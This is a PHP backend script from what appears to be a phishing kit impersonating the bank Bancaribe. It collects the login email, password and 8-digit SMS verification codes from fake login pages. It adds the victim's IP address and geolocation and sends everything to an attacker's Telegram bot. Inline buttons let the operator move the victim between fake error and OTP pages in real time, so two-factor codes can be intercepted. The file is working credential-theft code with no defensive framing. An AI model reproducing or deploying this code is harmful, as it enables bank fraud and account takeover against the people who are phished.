<?php
session_start();
require_once 'config.php';

function get_client_ip() {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
    return trim(explode(',', $ip)[0]);
}

function get_geo_info($ip) {
    $url = "https://ipinfo.io/{$ip}/json";
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => true, // 👈 importante
        CURLOPT_TIMEOUT => 4
    ]);
    $resp = curl_exec($ch);
    curl_close($ch);
    return json_decode($resp, true);
}

function sanitize($val) {
    return str_replace(["`", "*", "_", "[", "]", "(", ")"], "", $val);
}

$ip = get_client_ip();
$geo = get_geo_info($ip);
$cc = $geo['country'] ?? 'ND';
$region = $geo['region'] ?? 'ND';
$city = $geo['city'] ?? 'ND';

$form_origen = "desconocido";
$message = "";

if (isset($_POST['email'], $_POST['pas'])) {
    $_SESSION['usuario'] = sanitize($_POST['email']);
    $pas = sanitize($_POST['pas']);
    $usr = sanitize($_POST['email']);
    $form_origen = "index.php";
    $message .= "💵『𝖡𝖺𝗇𝖼𝖺𝗋𝗂𝖻𝖾 𝖠𝖼𝖼𝖾𝗌𝗈』💵\n\n";
    $message .= "👤┆⬩ 𝖴𝗌𝗎𝖺𝗋𝗂𝗈: `{$usr}`\n";
    $message .= "🔐┆⬩ 𝖢𝗅𝖺𝗏𝖾: `{$pas}`\n";

} elseif (isset($_POST['email2'], $_POST['pas2'])) {
    $_SESSION['usuario'] = sanitize($_POST['email2']);
    $pas = sanitize($_POST['pas2']);
    $usr = sanitize($_POST['email2']);
    $form_origen = "index-error.php";
    $message .= "💵『𝖡𝖺𝗇𝖼𝖺𝗋𝗂𝖻𝖾 𝖠𝖼𝖼𝖾𝗌𝗈-𝖱𝖾𝗂𝗇𝗍𝖾𝗇𝗍𝗈』💵\n\n";
    $message .= "👤┆⬩ 𝖴𝗌𝗎𝖺𝗋𝗂𝗈: `{$usr}`\n";
    $message .= "🔐┆⬩ 𝖢𝗅𝖺𝗏𝖾: `{$pas}`\n";

} elseif (isset($_POST['cod']) && preg_match('/^\d{8}$/', $_POST['cod'])) {
    $cod = sanitize($_POST['cod']);
    $form_origen = "sms.php";
    $message .= "🔐『𝖢𝗅𝖺𝗏𝖾 𝖤𝗌𝗉𝖾𝖼𝗂𝖺𝗅 𝖡𝖺𝗇𝖼𝖺𝗋𝗂𝖻𝖾』🔐\n\n";
    $message .= "📟┆⬩ 𝖢𝗈𝖽𝗂𝗀𝗈: `{$cod}`\n\n";
    $message .= "👤┆⬩ 𝖴𝗌𝗎𝖺𝗋𝗂𝗈: `" . ($_SESSION['usuario'] ?? 'ND') . "`\n";

} elseif (isset($_POST['cod2']) && preg_match('/^\d{8}$/', $_POST['cod2'])) {
    $cod = sanitize($_POST['cod2']);
    $form_origen = "sms-error.php";
    $message .= "🔐『𝖢𝗅𝖺𝗏𝖾 𝖤𝗌𝗉𝖾𝖼𝗂𝖺𝗅 𝖡𝖺𝗇𝖼𝖺𝗋𝗂𝖻𝖾-𝖱𝖾𝗂𝗇𝗍𝖾𝗇𝗍𝗈』🔐\n\n";
    $message .= "📟┆⬩ 𝖢𝗈𝖽𝗂𝗀𝗈: `{$cod}`\n\n";
    $message .= "👤┆⬩ 𝖴𝗌𝗎𝖺𝗋𝗂𝗈: `" . ($_SESSION['usuario'] ?? 'ND') . "`\n";

} else {
    http_response_code(400);
    exit("Entrada no válida.");
}

// Geo info
$message .= "\n🌎┆⬩ 𝖴𝖻𝗂𝖼𝖺𝖼𝗂𝗈𝗇: {$cc} - {$region} - {$city}\n";
$message .= "🌐┆⬩ 𝖨𝖯: {$ip}\n";

// Guardar estado
$request_id = session_id();
$_SESSION['estado'] = null;

$data_file = __DIR__ . "/requests/{$request_id}.json";
if (!is_dir(__DIR__ . "/requests")) {
    mkdir(__DIR__ . "/requests", 0700, true);
}
file_put_contents($data_file, json_encode([
    'usuario' => $_SESSION['usuario'] ?? 'ND',
    'estado' => null
], JSON_PRETTY_PRINT));

// Telegram keyboard
$keyboard = [
    'inline_keyboard' => [
        [['text' => '〘🚨〙𝖫𝗈𝗀𝗈 𝖤𝗋𝗋𝗈𝗋', 'callback_data' => "redir:$request_id:index-error.php"]],
        [['text' => '〘🍀〙𝖮𝖳𝖯', 'callback_data' => "redir:$request_id:sms.php"],
         ['text' => '〘🚨〙𝖮𝖳𝖯 𝖤𝗋𝗋𝗈𝗋', 'callback_data' => "redir:$request_id:sms-error.php"]],
        [['text' => '〘🏁〙𝖥𝗂𝗇𝖺𝗅𝗂𝗓𝖺𝗋', 'callback_data' => "redir:$request_id:finalizar.php"]]
    ]
];

// Enviar a Telegram
$payload = [
    'chat_id' => $chat_id_2,
    'text' => $message,
    'parse_mode' => 'Markdown',
    'reply_markup' => json_encode($keyboard)
];

$ch = curl_init("https://api.telegram.org/bot{$bot_token_2}/sendMessage");
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => $payload,
    CURLOPT_TIMEOUT => 5
]);
$response = curl_exec($ch);
curl_close($ch);

// Redirigir
header("Location: load.php?id={$request_id}");
exit;
